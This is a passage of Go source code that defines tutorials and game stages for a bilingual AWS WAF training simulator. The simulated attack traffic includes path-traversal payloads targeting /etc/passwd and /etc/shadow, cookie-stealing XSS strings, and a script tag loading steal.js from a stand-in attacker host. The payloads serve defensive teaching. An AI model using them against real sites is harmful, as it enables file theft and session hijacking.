			S(T("「個人」(Individual) のまま「IP アドレスの追加」(Add IP address) を押し、出てきた「IP アドレス (CIDR 表記)」(IP address (CIDR notation)) に "+blockedIP+"/32 と入力します。もう一度「IP アドレスの追加」を押して "+blockedRange+" も入力し、「IP セットを作成」(Create IP set) を押します。",
				"Keep \"Individual\" selected, click \"Add IP address\", and enter "+blockedIP+"/32 in the \"IP address (CIDR notation)\" field that appears. Click \"Add IP address\" again, enter "+blockedRange+", then click \"Create IP set\"."),
				T("IP アドレスは CIDR 表記で書きます。/ の後ろの数字は「先頭から何ビットが同じか」で、数字が小さいほど範囲が広くなります。/32 は 1 個だけ、/28 は 16 個、/24 は 256 個です。",
					"Addresses are written in CIDR notation. The number after / says how many leading bits are fixed; the smaller it is, the wider the range. /32 is a single address, /28 is 16 addresses, and /24 is 256."),
				T(blockedRange+" は 192.0.2.208 〜 192.0.2.223 の 16 個です。範囲の始まりは /28 の区切り (16 の倍数) に合わせる必要があります。隣の 192.0.2.224 からは別のネットワークで、そこには一般のお客様がいます。",
					blockedRange+" covers the 16 addresses 192.0.2.208–192.0.2.223. The range must start on a /28 boundary (a multiple of 16). The neighboring network starting at 192.0.2.224 belongs to regular customers.")),
			addOwnRule,
			S(T("「ルールタイプ」で「IP ベースのルール」(IP-based rule) を選び、「既存の IP セットを使用」(Use existing IP set) をオンのまま、「IP アドレスリスト」(IP address list) で {acl}-blocked-ips を選びます。ページ下の「ルール構成」の「ルール名」と「CloudWatch メトリクス名」には block-bad-ips と入力します。",
				"Set \"Rule type\" to \"IP-based rule\", keep \"Use existing IP set\" on, and select {acl}-blocked-ips under \"IP address list\". Under \"Rule configuration\" at the bottom of the page, enter block-bad-ips as the \"Rule name\" and the \"CloudWatch metric name\"."),
				T("IP ベースのルールは、送信元の IP が IP セットに載っているかだけで判定する、いちばん単純なルールです。テキスト変換などの設定はありません。",
					"An IP-based rule is the simplest rule: it only checks whether the source IP is in the IP set. There are no text transformations or other settings."),
				T("IP 以外の条件 (パスなど) と組み合わせたいときは、カスタムルールの「検査」で「以下の IP アドレスから発信されています:」(Originates from an IP address in) を条件の 1 つとして使います (ゲームモードで使います)。",
					"To combine it with other conditions (such as the path), use \"Originates from an IP address in\" under \"Inspect\" as one condition of a custom rule (you'll do this in game mode).")),
			xffStep,
			blockAndSave,
			waitAndStart,
		},
		Duration: 30 * time.Second,
		Patterns: []Pattern{
			{Attack, T("攻撃者リストの単独 IP ("+blockedIP+")", "Listed single address ("+blockedIP+")"), 15, func(r *rand.Rand) Request {
				req := browse(r)
				req.ClientIP = blockedIP
				return req
			}},
			{Attack, T("攻撃者リストのネットワーク ("+blockedRange+")", "Listed network ("+blockedRange+")"), 25, func(r *rand.Rand) Request {
				req := browse(r)
				req.ClientIP = fmt.Sprintf("192.0.2.%d", 208+r.IntN(16))
				return req
			}},
			{Benign, T("隣のネットワークの一般ユーザー (192.0.2.224/28)", "Regular users in the neighboring network (192.0.2.224/28)"), 20, func(r *rand.Rand) Request {
				req := browse(r)
				req.ClientIP = fmt.Sprintf("192.0.2.%d", 224+r.IntN(16))
				return req
			}},
			{Benign, lblBrowse, 40, browse},
		},
	})

	register(&Scenario{
		ID:       "tutorial-4-useragent",
		Title:    T("チュートリアル 4: 文字列マッチで攻撃ツールを見分ける", "Tutorial 4: Spot attack tools with string matching"),
		Tutorial: true,
		Summary: T(
			"脆弱性スキャナーが User-Agent に自分の名前を書いたまま探索してきます。ヘッダーの文字列で見分けてブロックします。",
			"Vulnerability scanners are probing the site with their own names in the User-Agent. Identify them by header string and block them.",
		),
		Topics: []Text{T("ヘッダーの検査", "Inspecting headers"), T("文字列マッチ", "String matching"), T("OR ステートメント", "OR statements"), T("Lowercase 変換", "Lowercase transformation")},
		Briefing: []Text{
			T("サイト全体に対して、既知の脆弱性スキャナー sqlmap と Nikto による探索が始まりました。/.env や /wp-login.php など、存在しないファイルも次々に要求されています。",
				"The well-known vulnerability scanners sqlmap and Nikto have started probing the whole site, requesting files that don't exist such as /.env and /wp-login.php."),
			T("送信元 IP は毎回変わるため、IP では止められません。ただし、どちらのツールもリクエストの User-Agent ヘッダーに自分の名前を書いています。",
				"The source IP changes every time, so IP rules won't help. However, both tools put their own name in the User-Agent header."),
			T("ツールによって sqlmap / Nikto のように大文字・小文字の書き方が違うので、すべて小文字に変換してから比べると、1 つの書き方で両方に対応できます。",
				"The tools use different capitalization (sqlmap vs. Nikto). Converting everything to lowercase before comparing lets one spelling cover both."),
			clearNote,
		},
		Steps: []Step{
			addOwnRule,
			S(T("「ルールタイプ」で「カスタムルール」(Custom rule) を選び、ページ下の「ルール構成」の「ルール名」と「CloudWatch メトリクス名」に block-scanners と入力します。", "Set \"Rule type\" to \"Custom rule\", and under \"Rule configuration\" at the bottom of the page, enter block-scanners as the \"Rule name\" and the \"CloudWatch metric name\"."),
				T("1 つのルールに複数の条件を入れると、関連する条件をまとめて管理できます。ログにもこのルール名で出るので、「スキャナーを止めた」ことがすぐわかります。",
					"Putting several statements in one rule lets you manage related conditions together, and the logs show this single rule name, making it clear a scanner was stopped.")),
			S(T("「ルール条件」(Rule condition) の「条件を追加」(Add condition) を押して条件を 2 行にし、左上のメニューを「次のすべてに一致:」(Match all of the following) から「次のいずれかに一致:」(Match any of the following) に変えます。", "Under \"Rule condition\", choose \"Add condition\" so there are two rows, then change the menu at the top left from \"Match all of the following\" to \"Match any of the following\"."),
				T("「次のいずれかに一致:」(OR) は、どれか 1 つの条件に一致すればルールが一致します。sqlmap と nikto のどちらかが含まれていれば止めたいので OR を使います。既定の「次のすべてに一致:」(AND) のままだと、両方の名前を含む User-Agent しか止まりません。",
					"With \"Match any of the following\" (OR), the rule matches if any condition matches. You want to stop requests containing either sqlmap or nikto, so use OR. With the default, \"Match all of the following\" (AND), only a User-Agent containing both names would be blocked."),
				T("行と行のあいだの表示が AND から「または」(OR) に変わります。「グループを追加」(Add group) を使うと、AND と OR を入れ子にした条件も作れます。",
					"The label between the rows changes from AND to OR. With \"Add group\", you can also nest AND and OR conditions.")),
			S(T("1 行目: 「検査」(Inspect) で「単一ヘッダー」(Single header) を選び、「ヘッダーフィールド名」(Header field name) に user-agent と入力します。",
				"Row 1: set \"Inspect\" to \"Single header\" and enter user-agent as the \"Header field name\"."),
				T("単一ヘッダーは、名前を指定した 1 つのヘッダーの値だけを調べます。ヘッダー名の大文字・小文字は区別されないので、User-Agent と書いても同じです。",
					"Single header inspects the value of one named header. Header names are case-insensitive, so User-Agent works the same."),
				T("「すべてのヘッダー」(All headers) を選ぶと、すべてのヘッダーをまとめて調べられます (キーだけ・値だけ・両方を選べます)。どのヘッダーに来るかわからない攻撃に使います。",
					"All headers inspects every header at once (keys, values, or both). Use it for attacks that may arrive in any header.")),
			S(T("1 行目: 「一致」(Match) で「文字列を含む」(Contains string) を選び、「値」(Values) に sqlmap と入力します。行の右端の歯車アイコンを押し、「条件オプション」の「テキスト変換」で「小文字」(Lowercase) を選びます。",
				"Row 1: set \"Match\" to \"Contains string\" and enter sqlmap in \"Values\". Choose the gear icon at the right end of the row, and under \"Text transformation\" in \"Condition options\", choose \"Lowercase\"."),
				T("文字列を含むは、値のどこかにその文字列が含まれていれば一致します。単語を含む (Contains word) は、前後が英数字や _ 以外のとき (または値の先頭・末尾のとき) だけ一致します (sqlmap は一致し、mysqlmapper は一致しない)。文字列に完全に一致は完全一致、文字列で始まる / 文字列で終わるは前方・後方一致です。",
					"Contains string matches if the string appears anywhere in the value. Contains word only matches when it's surrounded by characters other than letters, digits, and _ (or sits at the start or end of the value) (sqlmap matches, mysqlmapper doesn't). Exactly matches string is an exact match, and Starts with string / Ends with string match the beginning or end."),
				T("文字列の比較は大文字・小文字を区別します。テキスト変換の小文字で値を小文字にしてから比べると、SQLMap や SQLMAP も止められます。その場合、「値」も小文字で書きます。",
					"String comparison is case-sensitive. Lowercasing the value first catches SQLMap and SQLMAP too; in that case, write the value to match in lowercase as well.")),
			S(T("2 行目: 同じように単一ヘッダー (user-agent)・文字列を含むで nikto と入力し、歯車アイコンから「小文字」を選びます。",
				"Row 2: likewise, use Single header (user-agent) with Contains string nikto, and choose \"Lowercase\" from the gear icon."),
				T("テキスト変換は条件ごとに設定します。1 行目に付けた小文字は 2 行目には効かないので、こちらにも設定します。",
					"Text transformations are set per condition. The Lowercase on row 1 doesn't apply to row 2, so set it here too."),
				T("User-Agent は攻撃者が自由に書き換えられるので、この方法で止められるのは名乗ったままのツールだけです。偽装されたときの見分け方は、チュートリアル 6 の JA4 で学びます。",
					"Attackers can set the User-Agent to anything, so this only stops tools that announce themselves. You'll learn how to spot disguised tools with JA4 in Tutorial 6.")),
			blockAndSave,
			waitAndStart,
		},
		Duration: 30 * time.Second,
		Patterns: []Pattern{
			scanner(T("sqlmap による探索", "Probing by sqlmap"), "sqlmap/1.9.2#stable (https://sqlmap.org)", 20),
			scanner(T("Nikto による探索", "Probing by Nikto"), "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:007212)", 20),
			{Benign, lblBrowse, 60, browse},
		},
	})

	register(&Scenario{
		ID:       "tutorial-5-ratelimit",
		Title:    T("チュートリアル 5: レートベースルールで大量アクセスを止める", "Tutorial 5: Stop floods with a rate-based rule"),
		Tutorial: true,
		Summary: T(
			"1 つの IP アドレスから商品ページが大量に読み取られています。一定時間内のリクエスト数でブロックします。",
			"A single IP address is scraping product pages at high volume. Block it based on how many requests it sends in a time window.",
		),
		Topics: []Text{T("レートベースルール", "Rate-based rules"), T("集計キー", "Aggregation keys"), T("評価ウィンドウ", "Evaluation windows")},
		Briefing: []Text{
			T("競合他社のスクレイパーとみられるアクセスが、"+floodIP+" から 1 分あたり 60 回のペースで商品ページを読み取っています。",
				"What looks like a competitor's scraper is reading product pages from "+floodIP+" at 60 requests per minute."),
			T("リクエストの中身は普通の閲覧と同じなので、内容では見分けられません。このようなときは「同じ送信元から一定時間内に何回来たか」で判定するレートベースルールを使います。",
				"The requests look exactly like normal browsing, so you can't tell them apart by content. In cases like this, use a rate-based rule, which decides by how many requests the same source sends within a time window."),
			T("一般のお客様は 1 分に数回しかアクセスしません。", "Regular customers only make a few requests per minute."),
			T("レートベースルールはブロックが始まるまで少し時間がかかります。このチュートリアルは 120 秒間続き、最初の 60 秒の攻撃は採点しません。",
				"Rate-based rules take a little while to start blocking. This tutorial runs for 120 seconds, and attacks in the first 60 seconds are not scored."),
			clearNote,
		},
		Steps: []Step{
			addOwnRule,
			S(T("「ルールタイプ」で「レートベースのルール」(Rate-based rule) を選び、「ルール名」(Rule name) に rate-limit と入力します。", "Set \"Rule type\" to \"Rate-based rule\" and enter rate-limit as the \"Rule name\"."),
				T("レートベースルールは、リクエストを「集計キー」(送信元 IP など) ごとに数え、上限を超えたキーからのリクエストにアクションを適用します。中身では見分けられない大量アクセスに使います。",
					"A rate-based rule counts requests per aggregation key (such as source IP) and applies its action to keys that exceed the limit. Use it for floods you can't tell apart by content."),
				T("ブロックされるのは上限を超えている間だけです。アクセスが減って上限を下回ると、自動でブロックが解除されます。",
					"Blocking only lasts while the key is over the limit; once its traffic drops below the limit, it's unblocked automatically.")),
			S(T("「ルール条件」の「レート制限」(Rate limit) に 30、「評価ウィンドウ」(Evaluation window) に 1 分 (1 minute) を指定します。", "Under \"Rule condition\", set \"Rate limit\" to 30 and \"Evaluation window\" to 1 minute."),
				T("評価ウィンドウは、さかのぼって数える時間の長さです。1・2・5・10 分から選べます (既定は 5 分)。レート制限は、その時間内に許す回数です (最小 10、既定は 2000)。今回は「1 分に 30 回を超えたら止める」という意味になります。",
					"The evaluation window is how far back requests are counted: 1, 2, 5, or 10 minutes. The rate limit is how many requests are allowed in that window (minimum 10). Here, it means \"block anything over 30 requests per minute\"."),
				T("攻撃は 1 分に 60 回、一般のお客様は 1 分に数回なので、30 はその間にあります。上限は、正規のお客様の最大の使い方より十分に上にしておくのがコツです。",
					"The attacker sends 60 per minute and regular customers only a few, so 30 sits between them. The trick is to set the limit well above the heaviest legitimate usage."),
				T("集計はおおよその値で、上限を超えてからブロックが始まるまでに少し時間がかかります。そのため、このチュートリアルは最初の 60 秒の攻撃を採点しません。",
					"Counting is approximate, and blocking starts a little after a key goes over the limit. That's why this tutorial doesn't score attacks in the first 60 seconds.")),
			S(T("「ルール設定」(Rule configuration) を開き、「リクエスト集約」(Request aggregation) で「送信元 IP アドレス」ではなく「ヘッダーの IP アドレス」(IP address in header) を選びます。「ヘッダーフィールド名」は X-Forwarded-For、「IP アドレスフォールバックが無効です」(Invalid IP address fallback) は「一致なし」(No match) にします。",
				"Expand \"Rule configuration\" and, under \"Request aggregation\", choose \"IP address in header\" instead of \"Source IP address\". Set \"Header field name\" to X-Forwarded-For and \"Invalid IP address fallback\" to \"No match\"."),
				xffInHeader, xffFormat,
				T("IP ベースのルールと違い、レートベースのルールには「ヘッダー内の位置」の設定がありません。ヘッダーに IP が複数並んでいるときは、常に先頭 (左端) の IP で数えます。",
					"Unlike IP-based rules, rate-based rules have no \"Position inside header\" setting. When the header lists several IPs, the first (leftmost) one is always used for counting."),
				T("リクエスト集約には、ほかに「すべてカウント」(Count all、全体の合計で数える) と「カスタムキー」(Custom keys、ヘッダー・Cookie・クエリのパラメータ・URI パス・JA4 などを組み合わせて数える) があります。",
					"Other aggregation options are \"Count all\" (count all requests together) and \"Custom keys\" (count by a combination of headers, cookies, query parameters, URI path, JA4, and more)."),
				xffSpoof, xffFallback),
			S(T("「検査範囲とレート制限」(Scope of inspection and rate limiting) は「すべてのリクエストを考慮」(Consider all requests) のままにします。", "Keep \"Scope of inspection and rate limiting\" as \"Consider all requests\"."),
				T("「ルールステートメントの条件に一致するリクエストのみを考慮」(Only consider requests that match the criteria in a rule statement) を選ぶと、条件 (スコープダウンステートメント) に一致したリクエストだけを数えて、制限できます。たとえば「/login への POST だけを 1 分に 10 回まで」のように使います (ゲームモードのステージ 5 で使います)。",
					"Choosing \"Only consider requests that match the criteria in a rule statement\" counts and limits only requests matching a scope-down statement, e.g. \"at most 10 POSTs to /login per minute\" (you'll use this in game mode, stage 5).")),
			blockAndSave,
			waitAndStart,
		},
		Duration: 120 * time.Second,
		Warmup:   60 * time.Second,
		Patterns: []Pattern{
			{Attack, T("単一 IP からの大量アクセス ("+floodIP+")", "Flood from a single IP ("+floodIP+")"), 120, func(r *rand.Rand) Request {
				req := get(r, "/products/"+strconv.Itoa(100+r.IntN(900)), "")
				req.ClientIP = floodIP
				return req
			}},
			{Benign, lblBrowse, 60, browse},
		},
	})
}

// ---------------------------------------------------------------------------
// ゲーム: 手順なし。複数条件・例外・テキスト変換・既存ルールの見直しなど応用を扱う
// ---------------------------------------------------------------------------

func registerGames() {
	register(&Scenario{
		ID:    "game-1-fakebot",
		Title: T("ステージ 1: 偽物のクローラー", "Stage 1: The fake crawler"),
		Summary: T(
			"Googlebot を名乗るスクレイパーが現れました。本物の Googlebot は通し、偽物だけを止めてください。",
			"Scrapers are claiming to be Googlebot. Let the real Googlebot through and stop only the fakes.",
		),
		Topics: []Text{T("AND / NOT の組み合わせ", "Combining AND / NOT"), T("IP セット", "IP sets"), T("Lowercase 変換", "Lowercase transformation")},
		Briefing: []Text{
			T("商品ページを大量に読み取るアクセスがあり、User-Agent はどれも Googlebot を名乗っています。しかし、本物の Googlebot も毎日クロールしに来ているので、User-Agent だけで止めると検索結果からサイトが消えてしまいます。",
				"Something is reading product pages in bulk, and every request claims to be Googlebot in its User-Agent. But the real Googlebot also crawls every day, so blocking on User-Agent alone would make the site disappear from search results."),
			T("Google が公開しているクローラーの IP 範囲は "+googleRange+" です（この演習での設定）。本当のアクセス元 IP は X-Forwarded-For ヘッダーの先頭にあります。",
				"Google's published crawler IP range is "+googleRange+" (for this exercise). The real client IP is the first address in the X-Forwarded-For header."),
			T("偽物の中には、googlebot の大文字・小文字を変えて書いているものもあります。", "Some of the fakes write googlebot with different capitalization."),
		},
		Hints: []Text{
			T("「User-Agent に googlebot を含む」AND「IP が Google の範囲ではない」という 2 つの条件を両方満たすものをブロックします。",
				"Block requests that meet both conditions: \"User-Agent contains googlebot\" AND \"IP is not in Google's range\"."),
			T("Google の IP 範囲で IP セットを作り、NOT ステートメントで「含まれない」を表現します。IP セットのステートメントでは X-Forwarded-For を使う設定を忘れずに。",
				"Create an IP set for Google's range and express \"not in\" with a NOT statement. Don't forget to configure the IP set statement to use X-Forwarded-For."),
			T("User-Agent の文字列マッチには Lowercase 変換をかけましょう。", "Apply the Lowercase transformation to the User-Agent string match."),
		},
		PrepSeconds: 420,
		Duration:    30 * time.Second,
		Patterns: []Pattern{
			{Attack, T("Googlebot を名乗るスクレイパー", "Scraper claiming to be Googlebot"), 25, func(r *rand.Rand) Request {
				return withUA(fromAttacker(get(r, "/products/"+strconv.Itoa(100+r.IntN(900)), ""), r), googlebotUA)
			}},
			{Attack, T("大文字で書いた偽 Googlebot", "Fake Googlebot in uppercase"), 15, func(r *rand.Rand) Request {
				return withUA(fromAttacker(get(r, "/products/"+strconv.Itoa(100+r.IntN(900)), ""), r), "Mozilla/5.0 (compatible; GOOGLEBOT/2.1)")
			}},
			{Benign, T("本物の Googlebot ("+googleRange+")", "The real Googlebot ("+googleRange+")"), 20, func(r *rand.Rand) Request {
				req := withUA(browse(r), googlebotUA)
				req.ClientIP = googleIP(r)
				return req
			}},
			{Benign, lblBrowse, 40, browse},
		},
	})

	register(&Scenario{
		ID:    "game-2-admin",
		Title: T("ステージ 2: 管理画面を守れ", "Stage 2: Protect the admin console"),
		Summary: T(
			"管理画面 /admin が外部から狙われています。オフィスからのアクセスだけを許可してください。",
			"The admin console at /admin is being targeted from outside. Allow access only from the office.",
		),
		Topics: []Text{T("URI パスの条件", "URI path conditions"), T("IP セット (許可リスト)", "IP sets (allow list)"), T("AND / NOT", "AND / NOT")},
		Briefing: []Text{
			T("管理画面 /admin は運営オフィスからしか使いません。ところが、世界中の IP アドレスから /admin 配下へのアクセスが届いています。",
				"The admin console at /admin is only ever used from the operations office. Yet requests to /admin and its subpages are arriving from IP addresses all over the world."),
			T("運営オフィスのグローバル IP アドレスは "+officeIP1+" と "+officeIP2+" です。本当のアクセス元 IP は X-Forwarded-For ヘッダーの先頭にあります。",
				"The office's public IP addresses are "+officeIP1+" and "+officeIP2+". The real client IP is the first address in the X-Forwarded-For header."),
			T("一般ユーザーが /admin 以外のページを見るのは自由です。オフィスの運営スタッフの作業も止めないでください。",
				"Regular users are free to view pages other than /admin. Don't block the office staff's work either."),
			T("/Admin のように大文字を混ぜたアクセスも観測されています（このサイトは大文字・小文字を区別せずに同じページを返します）。",
				"Requests with mixed case such as /Admin have also been seen (this site serves the same page regardless of case)."),
		},
		Hints: []Text{
			T("「URI path が /admin で始まる」AND「IP がオフィスの IP セットに含まれない」でブロックします。",
				"Block when \"URI path starts with /admin\" AND \"IP is not in the office IP set\"."),
			T("URI path の条件には Lowercase 変換をかけると /Admin も捕まえられます。", "Apply the Lowercase transformation to the URI path condition to catch /Admin as well."),
		},
		PrepSeconds: 420,
		Duration:    30 * time.Second,
		Patterns: []Pattern{
			admin(T("外部からの /admin アクセス", "External access to /admin"), "/admin"),
			admin(T("/admin 配下のサブページ", "Subpages under /admin"), "/admin/users"),
			admin(T("大文字で書いたパス", "Path written in uppercase"), "/Admin/settings"),
			{Benign, T("オフィスからの管理作業", "Admin work from the office"), 20, func(r *rand.Rand) Request {
				req := get(r, pick(r, []string{"/admin", "/admin/users", "/admin/settings"}), "")
				req.ClientIP = officeIP(r)
				return req
			}},
			{Benign, lblBrowse, 40, browse},
		},
	})

	register(&Scenario{
		ID:    "game-3-traversal",
		Title: T("ステージ 3: ダウンロード機能の悪用", "Stage 3: Abusing the download feature"),
		Summary: T(
			"ファイルダウンロード (GET /download?file=) で、サーバー内部のファイルを読み出そうとする攻撃です。エンコードによるすり抜けに注意してください。",
			"Attackers are using the file download endpoint (GET /download?file=) to read internal server files. Watch out for encoding tricks.",
		),
		Topics: []Text{T("テキスト変換の重ねがけ", "Chaining text transformations"), T("クエリパラメータの検査", "Inspecting query parameters"), T("誤検知への配慮", "Avoiding false positives")},
		Briefing: []Text{
			T("マニュアルや請求書を配布する GET /download?file=<ファイル名> に、ディレクトリを遡る指定（パストラバーサル）が届いています。成功するとサーバーの設定ファイルやパスワードファイルが盗まれます。",
				"GET /download?file=<filename>, which serves manuals and invoices, is receiving paths that climb up the directory tree (path traversal). If they succeed, server config and password files will be stolen."),
			T("単純な ../ のほか、エンコードを 2 回重ねたものや Windows 形式の区切り文字 (\\) を使ったものも観測されています。",
				"Besides plain ../, double-encoded variants and Windows-style separators (\\) have been seen."),
			T("正規のファイル名にはピリオドが 2 つ続くもの（例: release-notes_v1..v2.txt）もあります。ピリオドだけで判定すると誤検知になります。",
				"Some legitimate file names contain two consecutive dots (e.g. release-notes_v1..v2.txt). Matching on dots alone will cause false positives."),
		},
		Hints: []Text{
			T("検査対象は Query string、または file という名前のクエリパラメータ (Single query parameter) です。",
				"Inspect the Query string, or the query parameter named file (Single query parameter)."),
			T("%252e%252e%252f は URL decode を 2 回かけると ../ になります。テキスト変換は複数並べられます。",
				"%252e%252e%252f becomes ../ after URL-decoding twice. You can chain multiple text transformations."),
			T("../ と ..\\ の両方を見る必要があります。OR ステートメントか、正規表現パターンセットでまとめましょう。",
				"You need to catch both ../ and ..\\. Combine them with an OR statement or a regex pattern set."),
		},
		PrepSeconds: 420,
		Duration:    30 * time.Second,
		Patterns: []Pattern{
			traversal(T("基本的な ../ 指定", "Plain ../"), "../../../../etc/passwd"),
			traversal(T("二重 URL エンコード", "Double URL encoding"), "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
			traversal(T("Windows 形式の区切り文字", "Windows-style separators"), `..\..\..\windows\win.ini`),
			traversal(T("フィルター回避用の入れ子表記", "Nested sequences to evade filters"), "....//....//....//etc/shadow"),
			{Benign, T("正規のダウンロード", "Legitimate downloads"), 40, func(r *rand.Rand) Request {
				files := []string{"report-2026.pdf", "manuals/setup-guide.pdf", "invoices/INV-0042.pdf", "release-notes_v1..v2.txt", "catalog.2026..autumn.pdf"}
				return get(r, "/download", q("file", pick(r, files)))
			}},
			{Benign, lblBrowse, 20, browse},
		},
	})

	register(&Scenario{
		ID:    "game-4-cms",
		Title: T("ステージ 4: 編集者だけは HTML を書きたい", "Stage 4: Editors need to write HTML"),
		Summary: T(
			"XSS 対策のルールが、CMS で記事を書く編集者まで止めてしまっています。攻撃は止めたまま、例外を作ってください。",
			"Your XSS rule is also blocking the editors who write articles in the CMS. Keep stopping attacks, but carve out an exception.",
		),
		Topics: []Text{T("例外 (スコープを絞った除外)", "Exceptions (narrowly scoped)"), T("ルールの優先度", "Rule priority"), T("既存ルールの見直し", "Revisiting existing rules")},
		Briefing: []Text{
			T("チュートリアル 2 で作った XSS 対策のおかげで口コミ欄は守られています。ところが、記事を書く編集部から「CMS (POST /cms/articles) に記事を投稿できなくなった」と苦情が来ました。",
				"Thanks to the XSS rule from Tutorial 2, the review form is safe. But the editorial team is complaining that they can no longer publish articles to the CMS (POST /cms/articles)."),
			T("編集部は記事の中で script タグ（外部ウィジェットの埋め込み）や iframe を使います。編集部は運営オフィス（"+officeIP1+" / "+officeIP2+"）から投稿しています。",
				"Editors use script tags (embedded widgets) and iframes in their articles. They post from the operations office ("+officeIP1+" / "+officeIP2+")."),
			xffNote,
			T("一方、攻撃者は口コミ欄だけでなく、外部から CMS にもスクリプトを投稿しようとしています。",
				"Meanwhile, attackers are trying to post scripts not only to the review form but also to the CMS from outside."),
			T("オフィスから CMS への投稿だけを例外にし、それ以外の XSS はこれまでどおり止めてください。",
				"Make an exception only for CMS posts from the office, and keep blocking all other XSS as before."),
		},
		Hints: []Text{
			T("XSS のルールを「Body に XSS がある」AND NOT（「URI path が /cms で始まる」AND「IP がオフィスの IP セットに含まれる」）に作り直す方法があります。",
				"One approach: rebuild the XSS rule as \"body contains XSS\" AND NOT (\"URI path starts with /cms\" AND \"IP is in the office IP set\")."),
			T("別の方法として、XSS ルールより優先度の高い Allow ルールで「オフィスから /cms への投稿」を先に通す方法もあります。Allow はそこで評価が終わることに注意しましょう。",
				"Another approach: an Allow rule with higher priority than the XSS rule that lets \"office posts to /cms\" through first. Remember that Allow stops evaluation right there."),
			T("範囲を広げすぎないように。オフィスでも口コミ欄、外部から CMS は例外にしないでください。",
				"Don't make the exception too broad: neither the review form from the office nor the CMS from outside should be exempt."),
		},
		PrepSeconds: 480,
		Duration:    30 * time.Second,
		Patterns: []Pattern{
			{Attack, T("口コミ欄への script タグ", "script tag in the review form"), 12, func(r *rand.Rand) Request {
				return fromAttacker(comment(r, "<script>alert(document.cookie)</script>"), r)
			}},
			{Attack, T("口コミ欄への img onerror", "img onerror in the review form"), 12, func(r *rand.Rand) Request {
				return fromAttacker(comment(r, `<img src=x onerror=alert(1)>`), r)
			}},
			{Attack, T("外部から CMS へのスクリプト投稿", "Script posted to the CMS from outside"), 16, func(r *rand.Rand) Request {
				return fromAttacker(post(r, "/cms/articles", form("title", "お知らせ", "body", `<p>重要なお知らせ</p><script src="https://evil.example/steal.js"></script>`)), r)
			}},
			{Benign, T("編集部 (オフィス) からの記事投稿", "Articles posted by editors (office)"), 20, func(r *rand.Rand) Request {
				bodies := []string{
					`<h2>秋のセール開始！</h2><p>人気商品が最大 50% オフ。</p><script src="https://widgets.example.com/countdown.js"></script>`,
					`<p>新商品の紹介動画です。</p><iframe src="https://www.youtube.com/embed/abc123" allowfullscreen></iframe>`,
					`<p>レビューキャンペーン実施中</p><script>window.campaignId = "fall-2026";</script>`,
				}
				req := post(r, "/cms/articles", form("title", "編集部より", "body", pick(r, bodies)))
				req.ClientIP = officeIP(r)
				return req
			}},
			{Benign, lblComment, 20, benignComment},
			{Benign, lblBrowse, 20, browse},
		},
	})

	register(&Scenario{
		ID:    "game-5-bruteforce",
		Title: T("ステージ 5: ログインへの総当たりと社内 NAT", "Stage 5: Login brute force and a corporate NAT"),
		Summary: T(
			"1 つの IP アドレスから、ログイン (POST /login) にパスワードの総当たりが続きます。大口の取引先を巻き込まずに止めてください。",
			"A single IP address keeps brute-forcing passwords on the login endpoint (POST /login). Stop it without blocking a major business customer.",
		),
		Topics: []Text{T("スコープダウンステートメント", "Scope-down statements"), T("しきい値の設計", "Choosing thresholds"), T("既存ルールの見直し", "Revisiting existing rules")},
		Briefing: []Text{
			T("POST /login に対して、同じ送信元から 1 分間に 120 回のログイン試行が続いています。リクエストの中身は普通のログインと同じです。",
				"The same source is sending 120 login attempts per minute to POST /login. Each request looks just like a normal login."),
			T("大口の取引先では、多くの社員が 1 つの IP アドレス (社内 NAT, "+corpNATIP+") からサイトを閲覧しています。ログイン以外のページへのアクセスが 1 分あたり約 40 回あります。この会社のアクセスは止めないでください。",
				"At a major business customer, many employees browse the site through a single IP address (corporate NAT, "+corpNATIP+"), making about 40 requests per minute to pages other than login. Don't block this company."),
			xffNote,
			T("このステージは 150 秒間続きます。最初の 60 秒の攻撃は採点しません。", "This stage runs for 150 seconds. Attacks in the first 60 seconds are not scored."),
		},
		Hints: []Text{
			T("チュートリアル 5 のレート制限（しきい値 30、全リクエスト対象）は、社内 NAT も巻き込んでしまいます。",
				"The rate limit from Tutorial 5 (threshold 30, all requests) also catches the corporate NAT."),
			T("レートベースのルールの「検査範囲とレート制限」(Scope of inspection and rate limiting) で「ルールステートメントの条件に一致するリクエストのみを考慮」を選び、URI path が /login のものだけを数えるようにしましょう（スコープダウンステートメント）。",
				"In the rate-based rule's \"Scope of inspection and rate limiting\", choose \"Only consider requests that match the criteria in a rule statement\" and count only requests whose URI path is /login (a scope-down statement)."),
			T("ログインだけを数えるなら、しきい値を低くしても一般ユーザーを巻き込みません。全体のレート制限は、しきい値を上げるか見直しましょう。",
				"If you count only logins, a low threshold won't catch regular users. Raise or rethink the threshold of the site-wide rate limit."),
		},
		PrepSeconds: 480,
		Duration:    150 * time.Second,
		Warmup:      60 * time.Second,
		Patterns: []Pattern{
			{Attack, T("単一 IP からのパスワード総当たり", "Password brute force from a single IP"), 300, func(r *rand.Rand) Request {
				req := post(r, "/login", form("username", "admin", "password", fmt.Sprintf("pass%04d", r.IntN(10000))))
				req.ClientIP = bruteForceIP
				return req
			}},
			{Benign, T("一般ユーザーのログイン", "Regular users logging in"), 30, func(r *rand.Rand) Request {
				return post(r, "/login", form("username", fmt.Sprintf("user%03d", r.IntN(1000)), "password", "correct-horse-battery"))
			}},
			{Benign, T("社内 NAT からの大量閲覧", "Heavy browsing from the corporate NAT"), 100, func(r *rand.Rand) Request {
				req := browse(r)
				req.ClientIP = corpNATIP
				return req
			}},
			{Benign, lblBrowse, 40, browse},
		},
	})
}

func scanner(label Text, ua string, count int) Pattern {
	return Pattern{Attack, label, count, func(r *rand.Rand) Request {
		path := pick(r, []string{"/", "/.env", "/wp-login.php", "/admin", "/backup.zip", "/.git/config"})
		return withUA(fromAttacker(get(r, path, ""), r), ua)
	}}
}

func traversal(label Text, file string) Pattern {
	return Pattern{Attack, label, 10, func(r *rand.Rand) Request {
		return fromAttacker(get(r, "/download", q("file", file)), r)
	}}
}

func admin(label Text, path string) Pattern {
	return Pattern{Attack, label, 12, func(r *rand.Rand) Request {
		return fromAttacker(get(r, path, ""), r)
	}}
}
